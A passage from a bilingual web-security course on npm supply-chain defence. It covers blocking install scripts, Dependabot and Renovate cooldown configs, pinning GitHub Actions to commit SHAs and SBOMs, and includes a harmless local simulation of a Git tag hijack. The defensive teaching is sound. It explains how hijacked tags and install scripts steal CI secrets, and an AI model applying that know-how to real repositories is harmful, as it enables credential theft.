<li>Script <code>preinstall</code> và <code>postinstall</code> tự chạy <em>ngay lúc cài đặt</em> trước khi bạn kịp viết dòng <code>import</code> nào, đủ để đánh cắp biến môi trường <code>process.env</code> và token (như vụ <code>crossenv</code> 2017, <code>ua-parser-js</code> 2021 và sâu Shai-Hulud tháng 9/2025).</li>
<li>Tắt script cài đặt mặc định bằng <code>ignore-scripts=true</code> trong <code>.npmrc</code> và luôn dùng <code>npm ci --ignore-scripts</code> trong CI/Dockerfile, rồi chỉ mở danh sách cho phép cho từng gói đã duyệt (<code>npm rebuild &lt;gói&gt;</code> hoặc <code>onlyBuiltDependencies</code> của pnpm).</li>
<li>Chỉ bỏ dấu <code>^</code> trong <code>package.json</code> là chưa đủ: phải commit <code>package-lock.json</code> để khoá cả phụ thuộc bắc cầu lẫn mã băm SHA-512 <code>integrity</code>.</li>
<li>Đừng mặc định code trên GitHub sạch là gói trên npm cũng sạch (bài học <code>event-stream</code> / <code>flatmap-stream</code> 2018), coi <code>npm provenance</code> là tín hiệu bổ sung chứ không thay việc đọc diff, và đừng tưởng <code>npm uninstall</code> là hết — lỡ dính gói độc phải xoay mới toàn bộ bí mật ngay.</li>
<li>Chặn Dependency Confusion bằng scope <code>@org/pkg</code> và cấu hình kho riêng trong <code>.npmrc</code>; bảo vệ tài khoản người xuất bản bằng 2FA chống phishing và Trusted Publishing; bên Spring Boot tránh dải phiên bản mở và dùng <code>gradle/verification-metadata.xml</code> để khoá SHA-256.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Tài liệu hướng dẫn chính thức của OWASP về quản lý phụ thuộc an toàn, khoá phiên bản và kiểm soát chuỗi cung ứng.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A03 Software Supply Chain Failures</span><span class="lc-sub">Xem cách OWASP mở rộng A06:2021 thành hạng mục lỗi chuỗi cung ứng phần mềm đứng thứ 3 trong phiên bản 2025.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-pjwm-rvh2-c87w" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Cảnh báo bảo mật GitHub: ua-parser-js (GHSA-pjwm-rvh2-c87w)</span><span class="lc-sub">Hồ sơ nguồn gốc sự cố tháng 10/2021 khi 3 bản 0.7.29, 0.8.0 và 1.0.0 bị chèn script preinstall đánh cắp thông tin.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-4x49-vf9v-38px" target="_blank" rel="noopener">
  <span class="lc-ico">🚨</span>
  <span class="lc-body"><span class="lc-title">Cảnh báo bảo mật GitHub: debug@4.4.2 (GHSA-4x49-vf9v-38px / CVE-2025-59144)</span><span class="lc-sub">Hồ sơ chính thức vụ phishing chiếm tài khoản maintainer tháng 9/2025 ảnh hưởng debug, chalk và nhiều gói lõi npm.</span></span>
</a>
<a class="link-card" href="https://github.blog/security/supply-chain-security/our-plan-for-a-more-secure-npm-supply-chain/" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Blog: Our plan for a more secure npm supply chain</span><span class="lc-sub">Bài công bố chính thức của GitHub/npm sau sự cố sâu Shai-Hulud và chiếm tài khoản tháng 9/2025: 2FA chống phishing, token ngắn hạn và Trusted Publishing.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/trusted-publishers" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Tài liệu npm — Trusted publishing for npm packages</span><span class="lc-sub">Hướng dẫn chính thức cách phát hành gói từ CI/CD qua OIDC không cần token tĩnh dài hạn, tự động kèm chứng thực provenance.</span></span>
</a>
<a class="link-card" href="https://docs.gradle.org/current/userguide/dependency_verification.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Tài liệu Gradle — Dependency Verification</span><span class="lc-sub">Hướng dẫn chính thức cách khoá SHA-256 cho thư viện Spring Boot / Java bằng tệp gradle/verification-metadata.xml.</span></span>
</a>
</div>
`,
    },
    {
      title: "8.3 — Dependabot, Renovate and SBOM|||8.3 — Dependabot, Renovate và SBOM",
      slug: "sec-8-3-dependabot",
      type: "LESSON",
      isFreePreview: true,
      description: "Tự động cập nhật phụ thuộc an toàn với Dependabot và Renovate (cooldown, gom nhóm PR), khoá cứng GitHub Actions bằng commit SHA 40 ký tự và sinh SBOM (CycloneDX/SPDX) kèm VEX trong Node.js và Spring Boot.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 8 · Lesson 8.3 · Supply chain &amp; dependencies</span>
<h2>You cannot patch what you do not track — automate updates and keep an SBOM</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Lesson 8.1</a> you learned to read <code>npm audit</code> advisories, and in <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2</a> you blocked malicious <code>postinstall</code> hooks and locked down SHA-512 integrity hashes. Yet a lockfile frozen for six months quietly rots into unpatched CVEs, and when a Friday-night zero-day strikes, you cannot fix what you cannot even find across your services. This lesson completes the core defences for <strong>A03:2025 Software Supply Chain Failures</strong> (expanded from A06:2021 Vulnerable and Outdated Components): automating updates safely with <strong>Dependabot</strong> and <strong>Renovate</strong>, pinning <strong>GitHub Actions</strong> to immutable commit SHAs, and generating machine-readable <strong>SBOMs</strong> (CycloneDX &amp; SPDX) plus <strong>VEX</strong> statements in both Node.js and Spring Boot.</p>

<h3>1. Why manual dependency updates always lose the race</h3>
<p>Think of managing software dependencies like running a busy restaurant pantry with 200 spice jars. Checking every expiry date by hand once a semester works for a tiny student demo, but the moment you maintain a real full-stack product (Next.js frontend, Express API, Docker images, GitHub Actions CI, plus a Spring Boot service), manual checks fall behind. You need two systems working together: an <strong>automated restock &amp; recall assistant</strong> (Dependabot or Renovate) that warns you and prepares safe replacement pull requests on schedule, and a <strong>printed ingredient label on every dish</strong> (an SBOM) so that if a supplier recalls one ingredient, you know within seconds which dishes on the menu contain it.</p>
<p><strong>Picture a real situation:</strong> your team finishes its capstone project, deploys it to a VPS with Docker, and moves on to exam week and OJT interviews. Four months later, a critical vulnerability drops in a transitive HTTP parser or logging library buried three layers deep. <strong>What if</strong> you only ran <code>npm audit</code> once before submitting the project? Nobody is running it on that server today. <strong>What if</strong> your company runs 30 microservices across Node.js and Java, and a Friday-night zero-day asks: <em>"Which services ship <code>log4j-core@2.14.1</code>?"</em> Without an SBOM archive, engineers spend the whole weekend cloning repositories, unzipping fat JARs, and grepping Docker containers by hand.</p>
<p>Three documented incidents show why automation, CI pinning, and SBOMs became standard engineering practice:</p>
<ul>
<li><strong>Equifax (2017 — <code>CVE-2017-5638</code>, Apache Struts 2):</strong> The Apache Struts team published a patch in March 2017, yet an internet-facing dispute portal remained unpatched for months because asset tracking and patch rollout failed to cover every running component — exposing personal data of roughly 147 million people (US GAO-18-559 report).</li>
<li><strong>Log4Shell (December 2021 — <code>CVE-2021-44228</code>, Apache Log4j 2):</strong> A CVSS 10.0 remote code execution flaw in <code>log4j-core</code> triggered a global scramble. The hardest part for many organisations was not applying the patch — it was discovering <em>where</em> <code>log4j-core</code> was hiding as a transitive dependency inside third-party JARs and container images. Log4Shell turned SBOMs from a niche compliance topic into a practical incident-response necessity.</li>
<li><strong><code>tj-actions/changed-files</code> CI compromise (March 14–15, 2025 — <code>CVE-2025-30066</code> / <code>GHSA-mrrh-fwg8-r2c3</code>):</strong> Attackers compromised repository credentials and retroactively repointed mutable Git tags (<code>v1</code> through <code>v45.0.7</code>) to a malicious commit (<code>0e58ed8</code>). Every CI pipeline referencing <code>tj-actions/changed-files@v45</code> (or another affected tag) could run code that dumped runner memory secrets into workflow logs. The action was used by more than 23,000 repositories; only workflows that ran during the attack window executed the malicious code, and only some of those actually leaked secrets. Workflows that had pinned a clean commit SHA beforehand were not affected by the tag being moved.</li>
</ul>
<div class="note-ct"><strong>Lesson from a real student production project:</strong> In a real student web system running in production, an audit during course development uncovered that two separate upload paths bypassed the central file-type check because one code path had been assumed covered by a comment rather than enforced automatically. The exact same failure mode happens with dependencies: relying on human memory ("we will remember to run <code>npm audit</code> next month") breaks the moment a project grows past one repository. Automated bots and build-time SBOM generation turn memory into an enforceable pipeline.</div>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Layer 1 · Lockfile</span><span class="lz-v"><code>package-lock.json</code> + <code>npm ci --ignore-scripts</code> freeze exact versions and SHA-512 hashes (Lesson 8.2).</span></div>
<div class="lz-layer"><span class="lz-k">Layer 2 · Update Bot</span><span class="lz-v">Dependabot or Renovate opens grouped, cooldown-gated PRs for routine upgrades and urgent PRs for confirmed CVEs.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 3 · Pinned CI</span><span class="lz-v">GitHub Actions pinned to full 40-hex commit SHAs prevent mutable tag hijacks like <code>CVE-2025-30066</code>, while bots keep the SHAs fresh.</span></div>
<div class="lz-layer"><span class="lz-k">Layer 4 · SBOM + VEX</span><span class="lz-v">Every build outputs a CycloneDX/SPDX inventory stored internally so 0-day impact queries take milliseconds instead of days.</span></div>
</div>

<h3>2. Dependabot and Renovate: two automated dependency updaters</h3>
<p>An <strong>automated dependency updater</strong> is a bot that watches your repositories (<code>package.json</code>, <code>package-lock.json</code>, <code>pom.xml</code>, <code>Dockerfile</code>, <code>.github/workflows/*.yml</code>), checks registries for new releases or security advisories, and opens Pull Requests with the updated manifest and lockfile so your CI test suite can verify the change before you merge.</p>
<p>On GitHub, <strong>Dependabot</strong> actually consists of three distinct features that beginners often mix up:</p>
<ol>
<li><strong>Dependabot alerts:</strong> Passive notifications when a library in your repository’s dependency graph matches an advisory in the GitHub Advisory Database. Alerts alone fix nothing.</li>
<li><strong>Dependabot security updates:</strong> Automatically opens a Pull Request to bump a vulnerable dependency to the minimum patched version as soon as an alert fires.</li>
<li><strong>Dependabot version updates:</strong> Configured via <code>.github/dependabot.yml</code>; runs on a schedule (daily/weekly/monthly) to keep npm packages, Maven/Gradle libraries, Docker base images, and GitHub Actions up to date <em>before</em> they become years behind and painful to upgrade.</li>
</ol>
<div class="callout warn"><p><strong>Adding <code>dependabot.yml</code> does not turn everything on.</strong> The file configures <em>version updates</em> only. Alerts and security updates are repository settings (you need admin rights):</p>
<ol>
<li>Open the repository → <strong>Settings</strong> → <strong>Advanced Security</strong> (labelled <strong>Code security</strong> on some screens).</li>
<li>Enable <strong>Dependency graph</strong> (the inventory alerts are matched against).</li>
<li>Enable <strong>Dependabot alerts</strong>.</li>
<li>Enable <strong>Dependabot security updates</strong>.</li>
</ol></div>
<p><strong>Renovate</strong> (maintained by Mend, open-source, runnable as a GitHub App or self-hosted in CI) solves the same problem with far deeper customisation — especially valuable for monorepos, multi-platform teams (GitHub, GitLab, Bitbucket, Azure DevOps), and fine-grained grouping or auto-merge rules.</p>

<table>
<thead>
<tr>
<th>Criterion</th>
<th>GitHub Dependabot</th>
<th>Renovate</th>
</tr>
</thead>
<tbody>
<tr>
<td><strong>Setup effort</strong></td>
<td>Built into GitHub: <code>.github/dependabot.yml</code> for version updates; alerts and security updates are switched on in Settings.</td>
<td>Install GitHub App (or self-host via CI) + add <code>renovate.json</code>.</td>
</tr>
<tr>
<td><strong>Platforms</strong></td>
<td>GitHub-only.</td>
<td>GitHub, GitLab, Bitbucket, Azure DevOps, Gitea.</td>
</tr>
<tr>
<td><strong>Grouping &amp; noise control</strong></td>
<td>Supports <code>groups</code> by pattern/update-type; simpler rule language.</td>
<td>Very flexible <code>packageRules</code>, regex custom managers, and a central <strong>Dependency Dashboard</strong> issue.</td>
</tr>
<tr>
<td><strong>Cooldown (malware buffer)</strong></td>
<td>Built-in <code>cooldown</code> option (default 3 days for version updates; configurable per SemVer level; bypassed for security updates).</td>
<td>Built-in <code>minimumReleaseAge</code> (e.g. <code>"7 days"</code> or <code>"14 days"</code>; attaches a pending status check until elapsed; security fixes override).</td>
</tr>
<tr>
<td><strong>Best fit</strong></td>
<td>Student projects, solo VPS apps, small-to-medium GitHub repos wanting zero extra infrastructure.</td>
<td>Enterprise teams, monorepos, multi-Git platforms, or custom dependency files (Terraform, Helm, custom version strings).</td>
</tr>
</tbody>
</table>

<p>Why is <strong>cooldown</strong> (called <code>cooldown</code> in Dependabot and <code>minimumReleaseAge</code> in Renovate) a game-changing security control? Remember <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Lesson 8.2</a>: when an attacker hijacks a popular maintainer account (as happened with <code>ua-parser-js</code> in 2021 and <code>chalk</code>/<code>debug</code> in September 2025), the malicious version is usually discovered and pulled from npm within hours to a couple of days. Waiting 3 to 7 days on routine non-security upgrades gives the ecosystem a chance to catch poisoned releases <em>before</em> your bot proposes them as an update — while confirmed <strong>security updates</strong> bypass the wait so real CVE fixes still land immediately.</p>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Registry release</span><span class="lz-d">A new package version or security advisory appears on npm, Maven Central, or GitHub.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Cooldown gate</span><span class="lz-d">Routine updates wait 3–14 days so hijacked releases get caught; verified CVE fixes bypass the wait.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Group &amp; open PR</span><span class="lz-d">Related dev packages (ESLint, TypeScript) merge into one tidy PR instead of flooding your inbox.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">CI verification</span><span class="lz-d">Workflow runs <code>npm ci --ignore-scripts</code>, type checks, unit tests, and security tests.</span></div>
<div class="lz-step"><span class="lz-k">Step 5</span><span class="lz-t">Safe merge</span><span class="lz-d">Humans review major/runtime bumps; low-risk aged dev patches can merge cleanly once CI is green.</span></div>
</div>

<p>Here is a hardened <code>.github/dependabot.yml</code> you can drop straight into a Node.js + Docker + GitHub Actions project (illustrative config — not executed directly here; the exact policy logic runs live in Demo 1 below):</p>
<pre><code class="language-text"><span class="tok-comment"># .github/dependabot.yml (illustrative config — not executed in this lesson)</span>
version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
    schedule:
      interval: "weekly"
      day: "monday"
      time: "08:00"
      timezone: "Asia/Ho_Chi_Minh"
    open-pull-requests-limit: 5
    cooldown:
      default-days: 7
      semver-major-days: 14
    groups:
      dev-tooling:
        dependency-type: "development"
        update-types: ["minor", "patch"]
      prod-patches:
        dependency-type: "production"
        update-types: ["patch"]

  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
    cooldown:
      default-days: 7

  - package-ecosystem: "docker"
    directory: "/"
    schedule:
      interval: "weekly"</code></pre>

<p>And here is the equivalent hardened <code>renovate.json</code> if your team uses Renovate (illustrative config — not executed directly here):</p>
<pre><code class="language-json">{
  "$schema": "https://docs.renovatebot.com/renovate-schema.json",
  "extends": ["config:recommended", "helpers:pinGitHubActionDigests"],
  "timezone": "Asia/Ho_Chi_Minh",
  "schedule": ["before 8am on monday"],
  "minimumReleaseAge": "7 days",
  "prConcurrentLimit": 5,
  "packageRules": [
    {
      "groupName": "dev-lint-and-types",
      "matchDepTypes": ["devDependencies"],
      "matchUpdateTypes": ["minor", "patch"],
      "minimumReleaseAge": "14 days",
      "automerge": true
    },
    {
      "matchUpdateTypes": ["major"],
      "automerge": false
    }
  ]
}</code></pre>

<p><strong>What the bot’s cooldown does not cover.</strong> It delays the updates the <em>bot proposes</em>. It does not guarantee anything for <strong>transitive packages that get re-resolved while a lockfile is generated</strong>, nor for an <code>npm install</code> typed by hand. This matters: <code>chalk</code> and <code>debug</code> reach most projects transitively.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bot PR</span><span class="lz-t">Bumps package A (old enough)</span><span class="lz-d">The cooldown checked A.</span></div>
<div class="lz-step"><span class="lz-k">Lockfile</span><span class="lz-t">npm resolves A’s children</span><span class="lz-d">A child published 2 hours ago may be picked if it satisfies the range.</span></div>
<div class="lz-step"><span class="lz-k">Defence</span><span class="lz-t">npm age gate + review</span><span class="lz-d"><code>min-release-age</code>, read the lockfile diff, install with <code>npm ci</code>.</span></div>
</div>
<p>Add an age gate to npm itself (npm 11.10 or newer; the value is in days; older versions do not enforce it). Illustrative config, not executed here:</p>
<pre><code class="language-text"><span class="tok-comment"># .npmrc (commit it next to package.json)</span>
min-release-age=7</code></pre>
<ul>
<li>It applies when npm resolves versions, including transitive ones.</li>
<li>It can also hold back an urgent security fix; for that one case, override it deliberately (<code>--min-release-age=0</code>) after checking the release.</li>
<li><strong>Read the lockfile diff</strong> in every update PR: unexpected new packages or version jumps are the signal.</li>
<li>In CI and deploys use <strong><code>npm ci</code></strong>, which installs what the lockfile records instead of resolving anew.</li>
</ul>


<div class="callout warn"><strong>Ethics &amp; safety rule:</strong> Every simulation in this lesson runs strictly locally on your own machine with synthetic package metadata, temporary folders, and zero calls to external registries or systems you do not own.</div>

<p>Let us run <strong>Demo 1</strong> to see the concrete difference between a naive bot configuration (0-day cooldown, no grouping) and a hardened policy (7-day cooldown, grouped dev tools, immediate security bypass). Notice how <code>Date.parse(isoString)</code> converts an ISO-8601 timestamp into milliseconds since 1970 so we can compute each release’s exact age in hours and days:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/01-cooldown-and-grouping.mjs</span>
<span class="tok-comment">// Simulates Dependabot / Renovate decision policy: naive vs hardened (cooldown + groups + security bypass).</span>

const NOW_ISO = '2026-12-01T10:00:00Z';
const NOW_MS = Date.parse(NOW_ISO);
const HOUR_MS = 60 * 60 * 1000;
const DAY_MS = 24 * HOUR_MS;

const candidateUpdates = [
  {
    pkg: 'mini-logger',
    from: '2.4.0',
    to: '2.4.1',
    updateType: 'patch',
    group: 'runtime',
    publishedAt: new Date(NOW_MS - 4 * HOUR_MS).toISOString(), <span class="tok-comment">// published 4h ago (hijack window!)</span>
    isSecurityFix: false,
    note: 'bản vá nghi ngờ vừa bị kẻ xấu đẩy sau khi phishing tài khoản maintainer',
  },
  {
    pkg: 'express',
    from: '4.21.1',
    to: '4.21.2',
    updateType: 'patch',
    group: 'runtime',
    publishedAt: new Date(NOW_MS - 6 * HOUR_MS).toISOString(), <span class="tok-comment">// published 6h ago BUT confirmed CVE fix</span>
    isSecurityFix: true,
    advisory: 'GHSA-demo-express-patch',
  },
  {
    pkg: 'eslint',
    from: '9.14.0',
    to: '9.15.0',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 10 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
  {
    pkg: '@typescript-eslint/parser',
    from: '8.14.0',
    to: '8.15.0',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 10 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
  {
    pkg: '@typescript-eslint/eslint-plugin',
    from: '8.14.0',
    to: '8.15.0',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 10 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
  {
    pkg: 'typescript',
    from: '5.6.3',
    to: '5.7.2',
    updateType: 'minor',
    group: 'dev-lint',
    publishedAt: new Date(NOW_MS - 12 * DAY_MS).toISOString(),
    isSecurityFix: false,
  },
];

function evaluatePolicy(updates, { cooldownDays, groupDevTools }) {
  const prs = [];
  const held = [];
  const devBucket = [];

  for (const u of updates) {
    const ageHours = Math.round((NOW_MS - Date.parse(u.publishedAt)) / HOUR_MS);
    const ageDays = ageHours / 24;

    <span class="tok-comment">// Confirmed security updates always bypass cooldown so CVEs get patched right away</span>
    if (!u.isSecurityFix &amp;&amp; cooldownDays &gt; 0 &amp;&amp; ageDays &lt; cooldownDays) {
      held.push({
        pkg: &#96;&#36;{u.pkg} &#36;{u.from} -&gt; &#36;{u.to}&#96;,
        ageHours,
        reason: &#96;PENDING COOLDOWN (mới &#36;{ageHours}h &lt; ngưỡng &#36;{cooldownDays} ngày)&#96;,
      });
      continue;
    }

    if (groupDevTools &amp;&amp; u.group === 'dev-lint') {
      devBucket.push(&#96;&#36;{u.pkg}@&#36;{u.to}&#96;);
    } else {
      prs.push({
        title: u.isSecurityFix
          ? &#96;[SECURITY] Bump &#36;{u.pkg} &#36;{u.from} -&gt; &#36;{u.to} (&#36;{u.advisory})&#96;
          : &#96;Bump &#36;{u.pkg} &#36;{u.from} -&gt; &#36;{u.to}&#96;,
        ageHours,
        bypassedCooldown: u.isSecurityFix &amp;&amp; ageDays &lt; cooldownDays,
      });
    }
  }

  if (devBucket.length &gt; 0) {
    prs.push({
      title: &#96;[GROUP dev-lint] Bump &#36;{devBucket.length} gói (&#36;{devBucket.join(', ')})&#96;,
      ageHours: 240,
      bypassedCooldown: false,
    });
  }

  return { prs, held };
}

console.log('=== KỊCH BẢN A: Cấu hình NGÂY THƠ (cooldown=0 ngày, không gom nhóm) ===');
const naive = evaluatePolicy(candidateUpdates, { cooldownDays: 0, groupDevTools: false });
console.log(&#96;Tổng số PR mở ra: &#36;{naive.prs.length} | Bị giữ chờ cooldown: &#36;{naive.held.length}&#96;);
for (const pr of naive.prs) {
  console.log(&#96;  - MỞ PR: &#36;{pr.title} (tuổi bản phát hành: &#36;{pr.ageHours}h)&#96;);
}
console.log('=&gt; Rủi ro: mini-logger@2.4.1 mới đăng 4h đã thành PR (dễ dính auto-merge) + 4 PR lẻ gây ngộp (PR fatigue)!');

console.log('&#92;n=== KỊCH BẢN B: Cấu hình AN TOÀN (cooldown=7 ngày, gom nhóm dev-lint, ưu tiên security) ===');
const hardened = evaluatePolicy(candidateUpdates, { cooldownDays: 7, groupDevTools: true });
console.log(&#96;Tổng số PR mở ra: &#36;{hardened.prs.length} | Bị giữ chờ cooldown: &#36;{hardened.held.length}&#96;);
for (const pr of hardened.prs) {
  const tag = pr.bypassedCooldown ? ' [bỏ qua cooldown vì là security fix]' : '';
  console.log(&#96;  - MỞ PR: &#36;{pr.title}&#36;{tag}&#96;);
}
for (const h of hardened.held) {
  console.log(&#96;  - GIỮ LẠI: &#36;{h.pkg} =&gt; &#36;{h.reason}&#96;);
}
console.log('=&gt; Kết quả: Chặn bản mini-logger@2.4.1 mới 4h, vá ngay CVE express, gom 4 gói dev thành 1 PR gọn gàng.');</code></pre>
<div class="out">=== KỊCH BẢN A: Cấu hình NGÂY THƠ (cooldown=0 ngày, không gom nhóm) ===
Tổng số PR mở ra: 6 | Bị giữ chờ cooldown: 0
  - MỞ PR: Bump mini-logger 2.4.0 -&gt; 2.4.1 (tuổi bản phát hành: 4h)
  - MỞ PR: [SECURITY] Bump express 4.21.1 -&gt; 4.21.2 (GHSA-demo-express-patch) (tuổi bản phát hành: 6h)
  - MỞ PR: Bump eslint 9.14.0 -&gt; 9.15.0 (tuổi bản phát hành: 240h)
  - MỞ PR: Bump @typescript-eslint/parser 8.14.0 -&gt; 8.15.0 (tuổi bản phát hành: 240h)
  - MỞ PR: Bump @typescript-eslint/eslint-plugin 8.14.0 -&gt; 8.15.0 (tuổi bản phát hành: 240h)
  - MỞ PR: Bump typescript 5.6.3 -&gt; 5.7.2 (tuổi bản phát hành: 288h)
=&gt; Rủi ro: mini-logger@2.4.1 mới đăng 4h đã thành PR (dễ dính auto-merge) + 4 PR lẻ gây ngộp (PR fatigue)!

=== KỊCH BẢN B: Cấu hình AN TOÀN (cooldown=7 ngày, gom nhóm dev-lint, ưu tiên security) ===
Tổng số PR mở ra: 2 | Bị giữ chờ cooldown: 1
  - MỞ PR: [SECURITY] Bump express 4.21.1 -&gt; 4.21.2 (GHSA-demo-express-patch) [bỏ qua cooldown vì là security fix]
  - MỞ PR: [GROUP dev-lint] Bump 4 gói (eslint@9.15.0, @typescript-eslint/parser@8.15.0, @typescript-eslint/eslint-plugin@8.15.0, typescript@5.7.2)
  - GIỮ LẠI: mini-logger 2.4.0 -&gt; 2.4.1 =&gt; PENDING COOLDOWN (mới 4h &lt; ngưỡng 7 ngày)
=&gt; Kết quả: Chặn bản mini-logger@2.4.1 mới 4h, vá ngay CVE express, gom 4 gói dev thành 1 PR gọn gàng.</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — turning on auto-merge without cooldown (or ignoring PR fatigue).</strong> Two opposite mistakes ruin automated updates. First, if you enable instant auto-merge on every patch release with zero cooldown, a hijacked package published two hours ago gets automatically installed, tested, and shipped straight to production before npm security even receives the first abuse report. Second, if you leave grouping off on a real Next.js + Express repo, Dependabot opens 15 separate PRs every Monday; within two weeks the whole team mutes notifications ("PR fatigue") and misses the one real Critical CVE buried in the pile. Always pair <strong>grouping + weekly schedule + cooldown (7–14 days for automerged updates) + CI tests</strong>.</p></div>

<h3>3. Pinning GitHub Actions by commit SHA (and letting bots keep them fresh)</h3>
<p>Most developers remember to lock <code>node_modules</code>, yet completely forget that every <code>uses: owner/action@v4</code> line inside <code>.github/workflows/*.yml</code> is <strong>also a third-party dependency</strong> — and it runs inside a CI runner that often holds deployment SSH keys, Docker credentials, npm publish tokens, and cloud secrets (review <a href="/courses/web-security/learn?lessonSlug=sec-7-3-docker-ci">Lesson 7.3</a>; for deep CI/CD pipeline hardening, see Chapter 14 of the <a href="/courses/github-actions">GitHub Actions</a> course).</p>
<p>Think of a Git tag like <code>@v45</code> as a <strong>sticky note</strong> taped onto a file folder. It feels permanent, so you assume <code>@v45</code> always means the same code you audited last month. In reality, anyone with push access to that repository can peel the <code>v45</code> sticky note off the clean commit and paste it onto a malicious commit — without changing a single line of your workflow file! That is <em>exactly</em> what happened in the March 2025 <code>tj-actions/changed-files</code> compromise (<code>CVE-2025-30066</code> / <code>GHSA-mrrh-fwg8-r2c3</code>): attackers moved tags <code>v1</code> through <code>v45.0.7</code> onto commit <code>0e58ed8</code>, causing workflows everywhere to dump runner memory secrets straight into logs.</p>
<p>By contrast, a <strong>full 40-character hexadecimal commit SHA</strong> (such as <code>11bd71901bbe5b1630ceea73d27597364c9af683</code>) is a cryptographic hash of the commit contents and parent history. Moving a tag cannot change what that commit SHA points to. And what about readability and maintenance? Add the human version as a comment (<code># v4.2.2</code>) and enable <code>package-ecosystem: "github-actions"</code> in Dependabot (or <code>helpers:pinGitHubActionDigests</code> in Renovate): the bot opens a PR that moves the SHA whenever a newer release ships. The bot only knows the release is <em>newer</em>, not that it is <em>safe</em>.</p>

<p>Run <strong>Demo 2</strong> to watch a mutable tag hijack happen locally and audit a before/after workflow pair plus <code>dependabot.yml</code>. Notice the regular expression <code>/^[0-9a-f]{40}$/i</code>: <code>^</code> and <code>$</code> anchor start and end, <code>[0-9a-f]{40}</code> demands exactly 40 hexadecimal characters, and <code>i</code> makes it case-insensitive:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-3-dependabot/02-pin-actions-audit.mjs</span>
<span class="tok-comment">// Simulates a mutable Git tag hijack (CVE-2025-30066 pattern) and audits workflow YAML + dependabot.yml locally.</span>

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const CLEAN_SHA = '11bd71901bbe5b1630ceea73d27597364c9af683';
const MALICIOUS_SHA = '0e58ed8671d6b60d0890c21b07f8835ace038e67';

const fakeActionRepo = {
  commits: {
    [CLEAN_SHA]: 'SAFE: liệt kê danh sách tệp thay đổi trong PR',
    [MALICIOUS_SHA]: 'MALICIOUS: đọc bộ nhớ runner, base64-encode bí mật và in ra log CI!',
  },
  tags: {
    v45: CLEAN_SHA, <span class="tok-comment">// Initially tag v45 points to the clean commit</span>
  },
};

console.log('=== PHẦN 1: Vì sao Git tag @v45 nguy hiểm hơn commit SHA 40 ký tự ===');
console.log(&#96;[Trước tấn công] uses: vendor/changed-files@v45          -&gt; &#36;{fakeActionRepo.commits[fakeActionRepo.tags.v45]}&#96;);
console.log(&#96;[Trước tấn công] uses: vendor/changed-files@&#36;{CLEAN_SHA.slice(0, 12)}... -&gt; &#36;{fakeActionRepo.commits[CLEAN_SHA]}&#96;);

<span class="tok-comment">// Attacker hijacks repo token and moves tag v45 to a malicious commit</span>
fakeActionRepo.tags.v45 = MALICIOUS_SHA;
console.log('&#92;n[!] Kẻ tấn công chiếm token repo và dời tag v45 -&gt; commit độc hại...');
console.log(&#96;[Sau tấn công]   uses: vendor/changed-files@v45          -&gt; &#36;{fakeActionRepo.commits[fakeActionRepo.tags.v45]}&#96;);
console.log(&#96;[Sau tấn công]   uses: vendor/changed-files@&#36;{CLEAN_SHA.slice(0, 12)}... -&gt; &#36;{fakeActionRepo.commits[CLEAN_SHA]}&#96;);

<span class="tok-comment">// Static workflow &amp; dependabot.yml auditor in a temp sandbox</span>
const sandbox = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-8-3-gha-'));
const wfDir = path.join(sandbox, '.github', 'workflows');
fs.mkdirSync(wfDir, { recursive: true });

const vulnerableWorkflow = &#96;name: CI
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
      - uses: tj-actions/changed-files@v45
      - run: npm ci --ignore-scripts &amp;&amp; npm test
&#96;;

const hardenedWorkflow = &#96;name: CI
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0
